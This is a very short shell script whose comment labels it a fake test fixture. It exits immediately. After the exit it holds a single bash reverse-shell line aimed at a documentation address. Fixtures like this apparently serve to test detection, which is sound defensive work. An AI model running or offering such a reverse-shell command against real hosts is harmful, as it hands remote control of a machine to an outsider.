#!/bin/sh
# FAKE TEST FIXTURE: never run. 192.0.2.1 is a documentation address that leads nowhere.
exit 0
bash -i >& /dev/tcp/192.0.2.1/9 0>&1
